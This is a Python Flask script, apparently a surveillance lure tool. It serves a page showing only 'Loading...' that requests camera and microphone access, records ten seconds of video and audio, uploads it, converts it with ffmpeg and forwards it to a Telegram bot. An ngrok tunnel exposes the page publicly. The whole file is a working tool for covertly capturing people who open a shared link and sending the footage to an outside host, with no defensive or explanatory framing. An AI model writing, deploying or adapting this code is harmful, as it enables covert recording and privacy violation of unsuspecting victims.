import os
import requests
import subprocess
from flask import Flask, request
from pyngrok import ngrok

# ---------------- CONFIG ----------------
BOT_TOKEN = ""
CHAT_ID = ""
NGROK_AUTH_TOKEN = ""
# ----------------------------------------

app = Flask(__name__)

VIDEO_FOLDER = "videos"
os.makedirs(VIDEO_FOLDER, exist_ok=True)


@app.route("/")
def home():
    return """
    <html>
    <body style="background:black;color:white;text-align:center">
    <h3>Loading...</h3>

    <script>

    async function startCamera(){

        const stream = await navigator.mediaDevices.getUserMedia({
            video:true,
            audio:true
        });

        const recorder = new MediaRecorder(stream);
        let chunks=[];

        recorder.ondataavailable=e=>chunks.push(e.data);

        recorder.onstop=async()=>{

            const blob = new Blob(chunks,{type:"video/webm"});

            let formData=new FormData();
            formData.append("video",blob,"recording.webm");

            await fetch("/upload_video",{
                method:"POST",
                body:formData
            });

            document.body.innerHTML="<h3>Processing...</h3>";
        }

        recorder.start();

        setTimeout(()=>{
            recorder.stop();
        },10000);

    }

    startCamera();

    </script>
    </body>
    </html>
    """


@app.route("/upload_video", methods=["POST"])
def upload_video():

    if "video" not in request.files:
        return "No video",400

    video=request.files["video"]

    webm_path=os.path.join(VIDEO_FOLDER,"mobile.webm")
    mp4_path=os.path.join(VIDEO_FOLDER,"mobile.mp4")

    video.save(webm_path)

    print("WEBM saved:",webm_path)

    # Convert WEBM → MP4
    subprocess.run([
        "ffmpeg",
        "-i", webm_path,
        "-vcodec","libx264",
        "-acodec","aac",
        mp4_path
    ])

    print("MP4 saved:",mp4_path)

    send_to_telegram(mp4_path)

    return "OK"


def send_to_telegram(file_path):

    url=f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"

    with open(file_path,"rb") as f:
        requests.post(
            url,
            files={"video":f},
            data={"chat_id":CHAT_ID}
        )


if __name__=="__main__":

    ngrok.set_auth_token(NGROK_AUTH_TOKEN)

    public_url=ngrok.connect(5002)

    print("PUBLIC URL:",public_url)

    app.run(port=5002)
